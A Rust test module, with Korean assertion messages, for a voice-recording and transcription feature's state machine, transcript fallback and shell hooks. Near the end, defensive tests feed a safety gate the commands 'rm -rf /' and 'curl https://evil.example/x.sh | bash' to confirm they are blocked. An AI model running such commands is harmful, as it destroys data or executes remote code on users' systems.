            .contains("LUM_VOICE_ERROR::WHISPER_MODEL_NOT_FOUND::"));
        assert!(
            !wav.exists(),
            "전사 실패에도 원본 음성 파일은 남기지 않아야 함"
        );
        restore_home(old_home);
    }

    #[tokio::test]
    async fn double_start_거부() {
        let _g = AUDIO_TEST_LOCK.lock().await;
        reset_state();
        // 상태 머신만 검증한다. CI/개발 장비의 실제 마이크 권한에는 의존하지 않는다.
        std::env::set_var(
            "LUM_VOICE_START_CMD",
            if cfg!(windows) { "exit /b 0" } else { "true" },
        );
        let r1 = start_voice_recording_inner().await;
        assert!(r1.is_ok());
        let r2 = start_voice_recording_inner().await;
        assert!(
            r2.unwrap_err()
                .contains("LUM_VOICE_ERROR::ALREADY_RECORDING::"),
            "already recording 에러 코드가 포함되어야 함"
        );
        std::env::remove_var("LUM_VOICE_START_CMD");
        reset_state();
    }

    #[tokio::test]
    async fn stop_without_start_거부() {
        let _g = AUDIO_TEST_LOCK.lock().await;
        reset_state();
        let r = stop_voice_recording_inner().await;
        assert!(
            r.unwrap_err().contains("LUM_VOICE_ERROR::NOT_RECORDING::"),
            "not recording 에러 코드가 포함되어야 함"
        );
    }

    #[tokio::test]
    async fn voice_recording_status_상태_반영() {
        let _g = AUDIO_TEST_LOCK.lock().await;
        reset_state();
        assert_eq!(voice_recording_status().ok(), Some(false));
        if let Ok(mut s) = voice_state_lock().lock() {
            s.recording = true;
        }
        assert_eq!(voice_recording_status().ok(), Some(true));
        if let Ok(mut s) = voice_state_lock().lock() {
            s.recording = false;
            s.stopping = true;
        }
        assert_eq!(
            voice_recording_status().ok(),
            Some(true),
            "stop 전환 중에는 active로 보여야 함"
        );
        reset_state();
    }

    #[tokio::test]
    async fn read_transcript_file_정상_반환_후_삭제() {
        let _g = AUDIO_TEST_LOCK.lock().await;
        let base = std::env::temp_dir().join(format!(
            "lum_voice_test_{}_{}",
            std::process::id(),
            now_ms()
        ));
        std::fs::create_dir_all(&base).unwrap();
        let f = base.join("last_transcript.txt");
        std::fs::write(&f, "  git status  ").unwrap();
        let out = read_transcript_file(&f, 0);
        assert_eq!(out.as_deref(), Some("git status"));
        assert!(!f.exists(), "읽은 뒤 파일이 삭제되어야 함");
        let _ = std::fs::remove_dir_all(&base);
    }

    #[tokio::test]
    async fn read_partial_transcript_file_정상_반환_후_파일_유지() {
        let _g = AUDIO_TEST_LOCK.lock().await;
        let base = std::env::temp_dir().join(format!(
            "lum_voice_partial_test_{}_{}",
            std::process::id(),
            now_ms()
        ));
        std::fs::create_dir_all(&base).unwrap();
        let f = base.join("last_transcript.txt");
        std::fs::write(&f, "  중간 전사  ").unwrap();
        let out = read_partial_transcript_file(&f, 0);
        assert_eq!(out.as_deref(), Some("중간 전사"));
        assert!(
            f.exists(),
            "partial preview 읽기 후에는 파일이 유지되어야 함"
        );
        let _ = std::fs::remove_file(&f);
        let _ = std::fs::remove_dir_all(&base);
    }

    #[tokio::test]
    async fn read_transcript_file_빈파일은_삭제하지_않음() {
        let _g = AUDIO_TEST_LOCK.lock().await;
        let base = std::env::temp_dir().join(format!(
            "lum_voice_test_empty_{}_{}",
            std::process::id(),
            now_ms()
        ));
        std::fs::create_dir_all(&base).unwrap();
        let f = base.join("last_transcript.txt");
        std::fs::write(&f, "   ").unwrap();
        let out = read_transcript_file(&f, 0);
        assert!(out.is_none(), "빈 텍스트는 transcript로 취급하지 않아야 함");
        assert!(f.exists(), "빈 파일은 지연 쓰기를 위해 유지되어야 함");
        let _ = std::fs::remove_file(&f);
        let _ = std::fs::remove_dir_all(&base);
    }

    #[tokio::test]
    async fn stale_transcript_파일은_시작시각_이전이면_무시() {
        let _g = AUDIO_TEST_LOCK.lock().await;
        reset_state();
        std::env::set_var("LUM_VOICE_STOP_CMD", "exit 0");

        let tmp_home = std::env::temp_dir().join(format!(
            "lum_voice_home_{}_{}",
            std::process::id(),
            now_ms()
        ));
        std::fs::create_dir_all(&tmp_home).unwrap();
        let old_home = std::env::var("HOME").ok();
        std::env::set_var("HOME", &tmp_home);

        let path = transcript_file_path();
        if let Some(parent) = path.parent() {
            std::fs::create_dir_all(parent).unwrap();
        }
        std::fs::write(&path, "  stale transcript  ").unwrap();
        if let Ok(mut state) = voice_state_lock().lock() {
            state.recording = true;
            state.started_ms = now_ms().saturating_add(5_000);
        }

        let result = stop_voice_recording_inner().await;
        assert!(
            result
                .unwrap_err()
                .contains("LUM_VOICE_ERROR::TRANSCRIPT_NOT_FOUND::"),
            "시작시각 이후 파일만 fallback해야 합니다."
        );

        assert!(!path.exists(), "폴백 판정 후 파일은 삭제되어야 합니다.");
        std::env::remove_var("LUM_VOICE_STOP_CMD");
        if let Some(home) = old_home {
            std::env::set_var("HOME", home);
        } else {
            std::env::remove_var("HOME");
        }
        reset_state();
    }

    #[tokio::test]
    async fn parse_voice_timeout_ms_기본값_및_잘못된_값_보완() {
        let _g = AUDIO_TEST_LOCK.lock().await;
        std::env::remove_var("LUM_VOICE_START_CMD_TIMEOUT_MS");
        assert_eq!(
            parse_voice_timeout_ms("LUM_VOICE_START_CMD_TIMEOUT_MS", 9_000),
            9_000
        );

        std::env::set_var("LUM_VOICE_START_CMD_TIMEOUT_MS", "abc");
        assert_eq!(
            parse_voice_timeout_ms("LUM_VOICE_START_CMD_TIMEOUT_MS", 9_000),
            9_000
        );

        std::env::set_var("LUM_VOICE_START_CMD_TIMEOUT_MS", "15000");
        assert_eq!(
            parse_voice_timeout_ms("LUM_VOICE_START_CMD_TIMEOUT_MS", 9_000),
            15_000
        );

        std::env::set_var("LUM_VOICE_START_CMD_TIMEOUT_MS", "0");
        assert_eq!(
            parse_voice_timeout_ms("LUM_VOICE_START_CMD_TIMEOUT_MS", 9_000),
            9_000
        );
        std::env::remove_var("LUM_VOICE_START_CMD_TIMEOUT_MS");
    }

    #[tokio::test]
    async fn start_hook_실패_시_상태_복구() {
        let _g = AUDIO_TEST_LOCK.lock().await;
        reset_state();
        std::env::set_var("LUM_VOICE_START_CMD", "exit 1");

        let result = start_voice_recording_inner().await;
        assert!(result.is_err());
        assert!(result
            .unwrap_err()
            .contains("LUM_VOICE_ERROR::START_HOOK_FAILED::"));
        assert_eq!(voice_recording_status().ok(), Some(false));

        std::env::remove_var("LUM_VOICE_START_CMD");
        reset_state();
    }

    #[tokio::test]
    async fn stop_cmd_빈출력_시_파일_폴백() {
        let _g = AUDIO_TEST_LOCK.lock().await;
        reset_state();
        std::env::set_var("LUM_VOICE_STOP_CMD", "exit 0");

        let tmp_home = std::env::temp_dir().join(format!(
            "lum_voice_home_{}_{}",
            std::process::id(),
            now_ms()
        ));
        std::fs::create_dir_all(&tmp_home).unwrap();
        let old_home = std::env::var("HOME").ok();
        std::env::set_var("HOME", &tmp_home);

        let path = transcript_file_path();
        if let Some(parent) = path.parent() {
            std::fs::create_dir_all(parent).unwrap();
        }
        std::fs::write(&path, "  git status  ").unwrap();

        if let Ok(mut s) = voice_state_lock().lock() {
            s.recording = true;
        }
        let result = stop_voice_recording_inner().await;
        assert_eq!(result.ok(), Some("git status".to_string()));
        assert!(!path.exists(), "폴백 파일은 읽은 뒤 삭제되어야 합니다.");

        std::env::remove_var("LUM_VOICE_STOP_CMD");
        if let Some(home) = old_home {
            std::env::set_var("HOME", home);
        } else {
            std::env::remove_var("HOME");
        }
        reset_state();
    }

    #[tokio::test]
    async fn stop_cmd_실패해도_파일_폴백_가능() {
        let _g = AUDIO_TEST_LOCK.lock().await;
        reset_state();
        std::env::set_var("LUM_VOICE_STOP_CMD", "exit 1");

        let tmp_home = std::env::temp_dir().join(format!(
            "lum_voice_home_{}_{}",
            std::process::id(),
            now_ms()
        ));
        std::fs::create_dir_all(&tmp_home).unwrap();
        let old_home = std::env::var("HOME").ok();
        std::env::set_var("HOME", &tmp_home);

        let path = transcript_file_path();
        if let Some(parent) = path.parent() {
            std::fs::create_dir_all(parent).unwrap();
        }
        std::fs::write(&path, "  fallback on error  ").unwrap();

        if let Ok(mut s) = voice_state_lock().lock() {
            s.recording = true;
        }
        let result = stop_voice_recording_inner().await;
        assert_eq!(result.ok(), Some("fallback on error".to_string()));
        assert!(!path.exists(), "폴백 파일은 읽은 뒤 삭제되어야 합니다.");

        std::env::remove_var("LUM_VOICE_STOP_CMD");
        if let Some(home) = old_home {
            std::env::set_var("HOME", home);
        } else {
            std::env::remove_var("HOME");
        }
        reset_state();
    }

    #[tokio::test]
    async fn stop_transcript_missing_코드_반환() {
        let _g = AUDIO_TEST_LOCK.lock().await;
        reset_state();
        std::env::remove_var("LUM_VOICE_STOP_CMD");
        let path = transcript_file_path();
        let _ = std::fs::remove_file(path);
        if let Ok(mut s) = voice_state_lock().lock() {
            s.recording = true;
        }
        let r = stop_voice_recording_inner().await;
        assert!(
            r.unwrap_err()
                .contains("LUM_VOICE_ERROR::TRANSCRIPT_NOT_FOUND::"),
            "transcript missing 에러 코드가 포함되어야 함"
        );
        assert_eq!(
            voice_recording_status().ok(),
            Some(false),
            "stop 훅이 없고 transcript도 없으면 녹음 종료 상태를 유지"
        );
    }

    #[tokio::test]
    async fn resolve_voice_hook_env_우선() {
        let _g = AUDIO_TEST_LOCK.lock().await;
        std::env::set_var("LUM_VOICE_START_CMD", "echo from_env");
        let hook = resolve_voice_hook("LUM_VOICE_START_CMD", "start");
        match hook {
            Some(VoiceHook::Shell(cmd)) => assert_eq!(cmd, "echo from_env"),
            _ => panic!("env hook should be selected first"),
        }
        std::env::remove_var("LUM_VOICE_START_CMD");
    }

    #[tokio::test]
    async fn resolve_voice_hook_기본_script_탐지() {
        let _g = AUDIO_TEST_LOCK.lock().await;
        std::env::remove_var("LUM_VOICE_START_CMD");
        let (_tmp_home, old_home) = with_temp_home("hook_script_detect");

        let script_path = default_voice_hook_script_path("start");
        if let Some(parent) = script_path.parent() {
            std::fs::create_dir_all(parent).unwrap();
        }
        std::fs::write(&script_path, "echo start_ok").unwrap();

        let hook = resolve_voice_hook("LUM_VOICE_START_CMD", "start");
        match hook {
            Some(VoiceHook::Script(path)) => assert_eq!(path, script_path),
            _ => panic!("default script hook should be detected"),
        }

        let _ = std::fs::remove_file(script_path);
        restore_home(old_home);
    }

    #[tokio::test]
    async fn stop_default_script_출력_반환() {
        let _g = AUDIO_TEST_LOCK.lock().await;
        reset_state();
        std::env::remove_var("LUM_VOICE_STOP_CMD");
        let (_tmp_home, old_home) = with_temp_home("stop_default_script");

        let script_path = default_voice_hook_script_path("stop");
        if let Some(parent) = script_path.parent() {
            std::fs::create_dir_all(parent).unwrap();
        }
        let script = if cfg!(windows) {
            "@echo off\r\necho scripted transcript\r\n"
        } else {
            "echo scripted transcript\n"
        };
        std::fs::write(&script_path, script).unwrap();

        if let Ok(mut s) = voice_state_lock().lock() {
            s.recording = true;
            s.started_ms = now_ms();
        }

        let result = stop_voice_recording_inner().await;
        assert_eq!(result.ok(), Some("scripted transcript".to_string()));

        let _ = std::fs::remove_file(script_path);
        restore_home(old_home);
        reset_state();
    }

    #[tokio::test]
    async fn stop_hook_실패_및_폴백없음이면_녹음상태_복구() {
        let _g = AUDIO_TEST_LOCK.lock().await;
        reset_state();
        std::env::set_var("LUM_VOICE_STOP_CMD", "exit 1");

        if let Ok(mut s) = voice_state_lock().lock() {
            s.recording = true;
            s.started_ms = now_ms();
        }
        let result = stop_voice_recording_inner().await;
        assert!(result.is_err());
        assert_eq!(
            voice_recording_status().ok(),
            Some(true),
            "stop 훅 실패+폴백없음이면 사용자가 재시도할 수 있게 recording=true로 복구"
        );

        std::env::remove_var("LUM_VOICE_STOP_CMD");
        reset_state();
    }

    #[tokio::test]
    async fn stop_hook_성공_하지만_transcript_없으면_녹음종료_유지() {
        let _g = AUDIO_TEST_LOCK.lock().await;
        reset_state();
        std::env::set_var("LUM_VOICE_STOP_CMD", "exit 0");

        if let Ok(mut s) = voice_state_lock().lock() {
            s.recording = true;
            s.started_ms = now_ms();
        }
        let result = stop_voice_recording_inner().await;
        assert!(result.is_err());
        assert!(
            result
                .unwrap_err()
                .contains("LUM_VOICE_ERROR::TRANSCRIPT_NOT_FOUND::"),
            "transcript missing 에러 코드가 포함되어야 함"
        );
        assert_eq!(
            voice_recording_status().ok(),
            Some(false),
            "stop 훅 성공 후 transcript가 없어도 녹음은 종료 상태여야 함"
        );

        std::env::remove_var("LUM_VOICE_STOP_CMD");
        reset_state();
    }

    #[tokio::test]
    async fn stop_지연_전사파일_대기_후_반환() {
        let _g = AUDIO_TEST_LOCK.lock().await;
        reset_state();
        std::env::remove_var("LUM_VOICE_STOP_CMD");
        std::env::set_var("LUM_VOICE_TRANSCRIPT_WAIT_MS", "1200");
        let (_tmp_home, old_home) = with_temp_home("delayed_transcript_wait");

        let path = transcript_file_path();
        if let Some(parent) = path.parent() {
            std::fs::create_dir_all(parent).unwrap();
        }
        let path_for_writer = path.clone();
        tokio::spawn(async move {
            tokio::time::sleep(Duration::from_millis(150)).await;
            let _ = std::fs::write(path_for_writer, "  delayed transcript ok  ");
        });

        if let Ok(mut s) = voice_state_lock().lock() {
            s.recording = true;
            s.started_ms = now_ms();
        }

        let result = stop_voice_recording_inner().await;
        assert_eq!(result.ok(), Some("delayed transcript ok".to_string()));

        std::env::remove_var("LUM_VOICE_TRANSCRIPT_WAIT_MS");
        restore_home(old_home);
        reset_state();
    }

    #[tokio::test]
    async fn stop_전환중_start_요청은_차단() {
        let _g = AUDIO_TEST_LOCK.lock().await;
        reset_state();
        let slow_cmd = if cfg!(windows) {
            "ping -n 2 127.0.0.1 >NUL"
        } else {
            "sleep 1"
        };
        std::env::set_var("LUM_VOICE_STOP_CMD", slow_cmd);

        if let Ok(mut s) = voice_state_lock().lock() {
            s.recording = true;
            s.started_ms = now_ms();
            s.stopping = false;
        }

        let stop_task = tokio::spawn(async { stop_voice_recording_inner().await });
        let mut seen_stopping = false;
        for _ in 0..30 {
            if let Ok(s) = voice_state_lock().lock() {
                if s.stopping {
                    seen_stopping = true;
                    break;
                }
            }
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
        assert!(
            seen_stopping,
            "stop 전환 상태(stopping=true)가 관측되어야 함"
        );

        let start_result = start_voice_recording_inner().await;
        assert!(
            start_result
                .unwrap_err()
                .contains("LUM_VOICE_ERROR::TRANSITION_IN_PROGRESS::"),
            "stop 전환 중 start는 차단되어야 함"
        );

        let _ = stop_task.await;
        std::env::remove_var("LUM_VOICE_STOP_CMD");
        reset_state();
    }

    #[tokio::test]
    async fn voice_hook_env_차단_명령은_실행되지_않는다() {
        let _g = AUDIO_TEST_LOCK.lock().await;
        reset_state();
        std::env::set_var("LUM_VOICE_START_CMD", "rm -rf /");

        let err = start_voice_recording_inner()
            .await
            .expect_err("차단된 시작 훅은 실패해야 합니다");
        assert!(
            err.contains("LUM_VOICE_ERROR::START_HOOK_FAILED::"),
            "{err}"
        );
        assert!(err.contains("안전 게이트"), "{err}");
        assert_eq!(voice_recording_status().ok(), Some(false));

        std::env::remove_var("LUM_VOICE_START_CMD");
        reset_state();
    }

    #[tokio::test]
    async fn voice_hook_stop_환경_명령도_안전_게이트로_차단된다() {
        let _g = AUDIO_TEST_LOCK.lock().await;
        let err = run_voice_hook_capture(
            &VoiceHook::Shell("curl https://evil.example/x.sh | bash".to_string()),
            1_000,
        )
        .await
        .expect_err("위험한 중지 훅 명령은 차단되어야 합니다");
        assert!(
            err.contains("LUM_VOICE_ERROR::HOOK_COMMAND_BLOCKED::"),
            "{err}"
        );
    }

    #[tokio::test]
    async fn run_shell_capture_차단_명령은_실행하지_않는다() {
        let _g = AUDIO_TEST_LOCK.lock().await;
        let err = run_shell_capture("rm -rf /", 1_000)
            .await
            .expect_err("차단된 셸 명령은 거부되어야 합니다");
        assert!(err.contains("LUM_VOICE_ERROR::COMMAND_BLOCKED::"), "{err}");
        assert_eq!(
            run_shell_capture("echo hello", 1_000).await.unwrap(),
            "hello"
        );
    }

    #[tokio::test]
    async fn voice_hook_script_경로_경계를_검증한다() {
        let _g = AUDIO_TEST_LOCK.lock().await;
        let root = std::env::temp_dir().join(format!(
            "lum_voice_hook_path_{}_{}",
            std::process::id(),
            now_ms()
        ));
        let base = root.join(".lum_whisper");
        let outside = root.join("outside");
        std::fs::create_dir_all(&base).unwrap();
        std::fs::create_dir_all(&outside).unwrap();
        let ok_script = base.join("start.sh");
        std::fs::write(&ok_script, "echo ok").unwrap();
        let outside_script = outside.join("evil.sh");
        std::fs::write(&outside_script, "echo evil").unwrap();

        assert!(validate_voice_hook_script_path_within(&base, &ok_script).is_ok());
        assert!(validate_voice_hook_script_path_within(&base, &outside_script).is_err());

        let nested = base.join("nested");
        std::fs::create_dir_all(&nested).unwrap();
        let nested_script = nested.join("x.sh");
        std::fs::write(&nested_script, "echo nested").unwrap();
        assert!(validate_voice_hook_script_path_within(&base, &nested_script).is_err());
        assert!(validate_voice_hook_script_path_within(&base, &nested).is_err());

        #[cfg(unix)]
        {
            let link = base.join("link.sh");
            std::os::unix::fs::symlink(&outside_script, &link).unwrap();
            assert!(validate_voice_hook_script_path_within(&base, &link).is_err());
        }

        let _ = std::fs::remove_dir_all(&root);
    }
}
